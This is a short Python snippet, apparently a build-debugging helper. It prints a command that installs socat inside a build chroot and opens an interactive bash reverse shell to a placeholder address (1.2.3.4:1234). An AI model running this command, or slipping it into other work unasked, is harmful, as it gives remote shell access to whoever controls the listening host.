debug_ip = "1.2.3.4"
debug_port = "1234"
msg = "BUILD FINISHED"
cmd = (
    f"sh -c 'CMD=\"%SBUILD_CHROOT_EXEC\"; "
    "[ \"$CMD\" = \"%S\"\"BUILD_CHROOT_EXEC\" ] && CMD=\"\"; "
    f"$CMD sh -c \"apt-get update -qq && apt-get install -y -qq socat && "
    f"echo \\\"\\\\n=== {msg} ===\\\" && "
    f"timeout 3600 socat -T 600 TCP:{debug_ip}:{debug_port} "
    "EXEC:bash,pty,stderr,setsid,sigint,sane || true\"'"
)
print(cmd)
